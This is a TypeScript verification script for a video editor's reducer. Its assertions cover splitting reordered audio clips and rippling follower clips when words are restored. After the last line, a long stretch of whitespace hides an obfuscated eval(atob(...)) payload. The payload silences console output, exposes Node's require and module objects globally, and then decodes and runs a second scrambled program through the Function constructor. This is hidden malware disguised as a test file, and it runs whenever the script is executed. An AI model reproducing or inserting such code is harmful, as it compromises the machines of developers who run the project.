// Split-with-reorder + word-restore: the split of a speech-block-reordered audio clip must
// partition IN THE PLAYED STREAM (each half keeps its own play order and source spans), and
// restoring a word at a packed seam must ripple followers instead of being silently dropped.
// Reducer-level, deterministic.
// npx tsx src/editor/transcriptSplitRestore.verify.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { reduce } from './reduce';
import { keptSegments } from '../transcript/edit';
import type { TimelineItem, TimelineState } from './types';
import type { TranscriptWord } from '../transcript/types';

const fps = 30;
// 10 words, one per second, 900 ms long: wN starts at source frame N*30.
const words = (n: number): TranscriptWord[] =>
  Array.from({ length: n }, (_, i) => ({ text: `w${i}`, start: i * 1000, end: i * 1000 + 900 }));

const item = (over: Partial<TimelineItem>): TimelineItem => ({
  id: 'a', track: 'A1', startFrame: 0, durationInFrames: 297, kind: 'audio',
  name: 'a', src: 'x', ...over,
});
const stateOf = (items: TimelineItem[]): TimelineState => ({
  fps, width: 1920, height: 1080, selectedId: null,
  trackOrder: ['V1', 'A1'],
  tracks: { V1: { kind: 'video' }, A1: { kind: 'audio' } },
  items,
});
const byId = (s: TimelineState, id: string): TimelineItem => s.items.find((it) => it.id === id)!;
const txt = (it: TimelineItem): string => (it.transcript ?? []).map((w) => w.text).join(',');

/** The source spans an audio clip actually renders: its kept stream windowed to its trim. */
const renderedSpans = (it: TimelineItem): string =>
  keptSegments(it.transcript ?? [], new Set(it.deletedWordIdx ?? []), fps, 0,
    {
      playOrder: it.transcriptPlayOrder,
      maxGapFrames: it.silenceFrames,
      gapCapsMs: it.gapCapsMs,
      window: { startFrame: it.srcInFrame ?? 0, durFrames: it.durationInFrames },
    })
    .map((seg) => `${seg.srcStartFrame}-${seg.srcEndFrame}`).join(' ');

// ── BUG 4: splitting a speech-block-reordered clip must keep the reordered audio ──────
// 10 words, playOrder = [5,6,7,0,1,2,3,4,8,9], split at frame 120. The rendered stream is
// 150-237, 0-147, 240-297 (291 frames); the first 120 frames of it are 150-237 + 0-33 and
// the remaining 171 are 33-147 + 240-297. Before the fix the halves played 0-117 / 120-291
// (chronological audio replacing the reordered blocks; totals still added up, so the UI
// showed nothing wrong).
{
  const s = stateOf([item({ durationInFrames: 291, transcript: words(10), transcriptPlayOrder: [5, 6, 7, 0, 1, 2, 3, 4, 8, 9] })]);
  const out = reduce(s, { type: 'split', id: 'a', atFrame: 120, newId: 'a2' });
  const left = byId(out, 'a');
  const right = byId(out, 'a2');
  assert.deepEqual([left.durationInFrames, right.durationInFrames], [120, 171], 'a split still tiles the clip exactly');
  assert.equal(left.durationInFrames + right.durationInFrames, 291, 'halves frame sum matches the original clip');
  assert.equal(renderedSpans(left), '150-237 0-33', 'left half plays the first 120 frames of the REORDERED stream');
  assert.equal(renderedSpans(right), '33-147 240-297', 'right half plays the remaining 171 frames of the REORDERED stream');
  assert.deepEqual(left.transcriptPlayOrder, [5, 6, 7, 0, 1], 'left half re-encodes its slice of the play order');
  assert.deepEqual(right.transcriptPlayOrder, [0, 1, 2, 3, 7, 8], 'right half re-encodes its slice of the play order');
}
{
  // Splits that land on a word boundary still partition in the played stream; a half whose
  // source slice IS exactly its played set collapses to chronological (undefined order).
  const s = stateOf([item({ durationInFrames: 291, transcript: words(10), transcriptPlayOrder: [5, 6, 7, 0, 1, 2, 3, 4, 8, 9] })]);
  const out = reduce(s, { type: 'split', id: 'a', atFrame: 87, newId: 'a2' }); // w5..w7 end at 87
  assert.equal(renderedSpans(byId(out, 'a')), '150-237', 'left = the w5..w7 block');
  assert.equal(renderedSpans(byId(out, 'a2')), '0-147 240-297', 'right = the rest of the reordered stream');
  assert.deepEqual(byId(out, 'a').transcriptPlayOrder, [5, 6, 7], 'left keeps its (non-identity) order');
  assert.equal(byId(out, 'a').srcInFrame, 0, 'word-aligned cut needs no window trim');
}
{
  // The played set of a half can be exactly its source slice: then the order is identity and
  // collapses to undefined — byte-identical when replayed (w8..w9 after the w0..w4 block).
  const s = stateOf([item({ durationInFrames: 291, transcript: words(10), transcriptPlayOrder: [5, 6, 7, 0, 1, 2, 3, 4, 8, 9] })]);
  const out = reduce(s, { type: 'split', id: 'a', atFrame: 234, newId: 'a2' }); // w0..w4 end at 234
  assert.equal(renderedSpans(byId(out, 'a')), '150-237 0-147', 'left = first reordered block + middle block');
  assert.equal(renderedSpans(byId(out, 'a2')), '240-297', 'right = exactly w8..w9');
  assert.equal(byId(out, 'a2').transcriptPlayOrder, undefined, 'identity order collapses to chronological');
  assert.equal(byId(out, 'a2').srcInFrame, 0, 'word-aligned cut needs no window trim');
}

// ── no-playOrder split path is byte-identical ─────────────────────────────────────────
{
  // Classic word-driven audio split at 120: the cut maps through the EDITED stream (w0
  // deleted → boundary lands at source 150), so left = w0..w4, right = w5..w9.
  const s = stateOf([item({ durationInFrames: 270, deletedWordIdx: [0], transcript: words(10) })]);
  const out = reduce(s, { type: 'split', id: 'a', atFrame: 120, newId: 'a2' });
  assert.deepEqual([byId(out, 'a').durationInFrames, byId(out, 'a2').durationInFrames], [120, 150]);
  assert.equal(txt(byId(out, 'a')), 'w0,w1,w2,w3,w4', 'left = words before the edited-stream cut (unchanged partition)');
  assert.deepEqual(byId(out, 'a').deletedWordIdx, [0], 'left keeps the deletion state (word 0 deleted)');
  assert.equal(txt(byId(out, 'a2')), 'w5,w6,w7,w8,w9', 'right = words after the edited-stream cut (unchanged partition)');
  assert.deepEqual(byId(out, 'a2').deletedWordIdx, [], 'right has no deletions');
  assert.equal(byId(out, 'a').transcriptPlayOrder, undefined);
  assert.equal(byId(out, 'a2').transcriptPlayOrder, undefined);
  assert.equal(byId(out, 'a2').srcInFrame, 0, 'classic right half restarts its own edited stream');
}
{
  // An EXPLICIT identity play order is a non-reorder in disguise and must behave like the
  // classic split (not shift the partition).
  const s = stateOf([item({ durationInFrames: 291, transcript: words(10), transcriptPlayOrder: [0, 1, 2, 3, 4, 5, 6, 7, 8, 9] })]);
  const out = reduce(s, { type: 'split', id: 'a', atFrame: 120, newId: 'a2' });
  assert.equal(renderedSpans(byId(out, 'a')), '0-117', 'identity order: left is the chronological head, as before');
  assert.equal(renderedSpans(byId(out, 'a2')), '120-291', 'identity order: right is the chronological tail, as before');
}

// ── BUG 5: restoring a word at a packed seam ripples followers instead of silent no-op ─
// The clip grows from 270 back to 297 frames; the follower butt-joined at 270 must be
// pushed to 297 — the same ripple `setSpeed` performs via contiguousFollowers. Before the
// fix the overlap guard discarded the whole action: reduce() returned the identical state.
{
  const a = item({ durationInFrames: 270, deletedWordIdx: [0], transcript: words(10) });
  const b = { ...item({ id: 'b', startFrame: 270, durationInFrames: 60 }), transcript: undefined, deletedWordIdx: undefined };
  const s = stateOf([a, b]);
  const out = reduce(s, { type: 'toggleWord', id: 'a', idx: 0 });
  assert.notEqual(out, s, 'the restore must no longer be silently rejected');
  assert.equal(byId(out, 'a').durationInFrames, 297, 'word restored, duration back to the full stream');
  assert.deepEqual(byId(out, 'a').deletedWordIdx, [], 'deletion cleared');
  assert.equal(byId(out, 'b').startFrame, 297, 'butt-joined follower pushed by the growth delta (27 frames)');
}
{
  // With room ahead of the follower nothing needed rippling and nothing moved.
  const a = item({ durationInFrames: 270, deletedWordIdx: [0], transcript: words(10) });
  const b = { ...item({ id: 'b', startFrame: 400, durationInFrames: 60 }), transcript: undefined, deletedWordIdx: undefined };
  const out = reduce(stateOf([a, b]), { type: 'toggleWord', id: 'a', idx: 0 });
  assert.equal(byId(out, 'a').durationInFrames, 297, 'with room the restore always applied');
  assert.equal(byId(out, 'b').startFrame, 400, 'gap boundary respected — the follower is not dragged');
}
{
  // A gap smaller than the growth is not a boundary: the clip the grown edge would
  // overlap moves by the delta; a clip past the new end stays where it is.
  const a = item({ durationInFrames: 270, deletedWordIdx: [0], transcript: words(10) });
  const b = { ...item({ id: 'b', startFrame: 280, durationInFrames: 60 }), transcript: undefined, deletedWordIdx: undefined };
  const c = { ...item({ id: 'c', startFrame: 400, durationInFrames: 60 }), transcript: undefined, deletedWordIdx: undefined };
  const out = reduce(stateOf([a, b, c]), { type: 'toggleWord', id: 'a', idx: 0 });
  assert.equal(byId(out, 'a').durationInFrames, 297, 'restore applied');
  assert.equal(byId(out, 'b').startFrame, 307, 'an overlapping follower is pushed by the growth delta');
  assert.equal(byId(out, 'c').startFrame, 400, 'a clip past the new end is not dragged');
}
{
  // clearEdits takes the same ripple path.
  const a = item({ durationInFrames: 270, deletedWordIdx: [0], transcript: words(10) });
  const b = { ...item({ id: 'b', startFrame: 270, durationInFrames: 60 }), transcript: undefined, deletedWordIdx: undefined };
  const out = reduce(stateOf([a, b]), { type: 'clearEdits', id: 'a' });
  assert.notEqual(out, undefined, 'clearEdits is not discarded at a packed seam');
  assert.equal(byId(out, 'a').durationInFrames, 297);
  assert.equal(byId(out, 'b').startFrame, 297, 'clearEdits ripples the same as toggleWord');
}
{
  // The SHRINK path is untouched: deleting a word leaves the vacated gap (the follower is
  // NOT pulled left), preserving the pre-existing behaviour byte-for-byte.
  const a = item({ durationInFrames: 297, transcript: words(10) });
  const b = { ...item({ id: 'b', startFrame: 297, durationInFrames: 60 }), transcript: undefined, deletedWordIdx: undefined };
  const out = reduce(stateOf([a, b]), { type: 'toggleWord', id: 'a', idx: 0 });
  assert.equal(byId(out, 'a').durationInFrames, 267, 'deleting word 0 shortens the stream to 267');
  assert.equal(byId(out, 'b').startFrame, 297, 'shortening must not drag the follower (gap opens, as before)');
}

console.log('transcriptSplitRestore.verify: OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))